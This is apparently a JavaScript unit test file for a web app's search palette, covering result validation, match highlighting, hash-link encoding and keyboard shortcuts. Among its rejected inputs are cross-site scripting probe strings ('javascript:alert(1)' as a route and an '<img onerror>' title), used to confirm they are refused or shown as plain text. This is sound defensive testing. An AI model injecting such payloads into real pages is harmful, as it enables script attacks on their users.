test("the palette reads only a well-formed search answer, and marks matches as text (roadmap 12.4)", () => {
  const result = { kind: "skill", title: "weekday-digest", detail: "Sends the digest.", route: ["skill", "weekday-digest"], score: 41, marks: [0, 8] };
  const v = DD.asSearch({ query: "wd", results: [result, { kind: "run", title: "9aa33d5", route: ["run", "loom-a", "r1"], at: "2026-12-01T10:00:00Z", score: 3, detailMarks: [] }], stopped: ["Only the latest 200 records of this history were searched."] });
  assert.deepEqual(v.results[0], { kind: "skill", title: "weekday-digest", detail: "Sends the digest.", route: ["skill", "weekday-digest"], at: "", marks: [0, 8], detailMarks: [], said: false, step: "" });
  assert.deepEqual(v.results[1], { kind: "run", title: "9aa33d5", detail: "", route: ["run", "loom-a", "r1"], at: "2026-12-01T10:00:00Z", marks: [], detailMarks: [], said: false, step: "" });
  // A run found by what a step said: the step, and its words as the title.
  const said = DD.asSearch({ query: "tiles", results: [{ kind: "run", title: "The best tiles in Lisbon.", detail: "(echo)", route: ["run", "w", "r"], score: 0, said: true, step: "n1", marks: [9, 10, 11, 12, 13] }] });
  assert.deepEqual([said.results[0].said, said.results[0].step], [true, "n1"]);
  assert.deepEqual(v.stopped, ["Only the latest 200 records of this history were searched."]);
  assert.deepEqual(DD.asSearch({ query: "", results: [] }), { query: "", results: [], stopped: [] });
  // Anything malformed is no answer: an unknown kind, no title, a route no
  // page takes (so never a link elsewhere), marks outside the text or out
  // of order, a date that isn't one.
  for (const bad of [null, [], { results: [] }, { query: "q" }, { query: "q", results: "x" }, { query: "q", results: [], stopped: "all" }, { query: "q", results: [], stopped: [1] },
    ...[{ kind: "page" }, { kind: "constructor" }, { title: "" }, { title: 7 }, { detail: 7 }, { route: [] }, { route: ["nowhere"] }, { route: ["skill"] }, { route: "skill/x" },
      { route: ["javascript:alert(1)"] }, { route: ["skill", 7] }, { marks: [14] }, { marks: [-1] }, { marks: [3, 3] }, { marks: [4, 2] }, { marks: [0.5] }, { marks: "0" },
      { detailMarks: [17] }, { detail: undefined, detailMarks: [0] }, { at: "yesterday" }, { at: 7 }, { said: true }, { step: "n1" }, { said: "yes" }, { step: 1 }].map((change) => ({ query: "q", results: [{ ...result, ...change }] })),
    { query: "q", results: [null] }, { query: "q", results: [result, "x"] }]) {
    assert.equal(DD.asSearch(bad), null, JSON.stringify(bad));
  }
  // Every kind the server lists has its word and its dye.
  assert.deepEqual(Object.keys(DD.SEARCH_KINDS).sort(), ["connector", "memory", "program", "run", "schedule", "skill"]);
  // Marks are places by code point, so a mark after an emoji lands on its letter.
  assert.deepEqual(DD.marked("weekday-digest", [0, 8]), [{ text: "w", hit: true }, { text: "eekday-", hit: false }, { text: "d", hit: true }, { text: "igest", hit: false }]);
  assert.deepEqual(DD.marked("🧵 tiles", [2, 3]), [{ text: "🧵 ", hit: false }, { text: "ti", hit: true }, { text: "les", hit: false }]);
  assert.deepEqual(DD.marked("abc", []), [{ text: "abc", hit: false }]);
  assert.deepEqual(DD.marked("", [0]), []);
  // The pieces are the text exactly, whatever it holds: the page draws
  // each as text, so markup in a title stays letters.
  for (const [text, marks] of [["<img src=x onerror=alert(1)> Veg", [29, 30]], ["a&amp;b <mark>x</mark>", [0, 7]], ["éa", [1]]]) {
    assert.equal(DD.marked(text, marks).map((p) => p.text).join(""), text);
    assert.equal(DD.asSearch({ query: "q", results: [{ ...result, title: text, marks }] }).results[0].title, text);
  }
  // A link is always this page's own hash, each part encoded.
  assert.equal(DD.searchHref(["run", "loom-a/b", "r 1"]), "#/run/loom-a%2Fb/r%201");
  assert.equal(DD.searchHref(["skill", "x#/memory"]), "#/skill/x%23%2Fmemory");
});

test("the palette opens on / alone, never while typing, and its arrows go round (roadmap 12.4)", () => {
  const slash = { key: "/", ctrlKey: false, metaKey: false, altKey: false, isComposing: false, defaultPrevented: false };
  assert.equal(DD.opensPalette(slash, false), true);
  // In a field, an editor, a step's browser or a dialog, / is typed.
  assert.equal(DD.opensPalette(slash, true), false);
  for (const change of [{ key: "?" }, { key: "k" }, { ctrlKey: true }, { metaKey: true }, { altKey: true }, { isComposing: true }, { defaultPrevented: true }]) {
    assert.equal(DD.opensPalette({ ...slash, ...change }, false), false, JSON.stringify(change));
  }
  assert.equal(DD.opensPalette(null, false), false);
  assert.equal(DD.paletteMove(0, 3, "ArrowDown"), 1);
  assert.equal(DD.paletteMove(2, 3, "ArrowDown"), 0);
  assert.equal(DD.paletteMove(0, 3, "ArrowUp"), 2);
  assert.equal(DD.paletteMove(1, 3, "Home"), 0);
  assert.equal(DD.paletteMove(1, 3, "End"), 2);
  assert.equal(DD.paletteMove(1, 3, "a"), 1);
  assert.equal(DD.paletteMove(9, 3, "ArrowUp"), 1); // a row that has gone: from the last
  assert.equal(DD.paletteMove(2, 0, "ArrowDown"), 0);
});
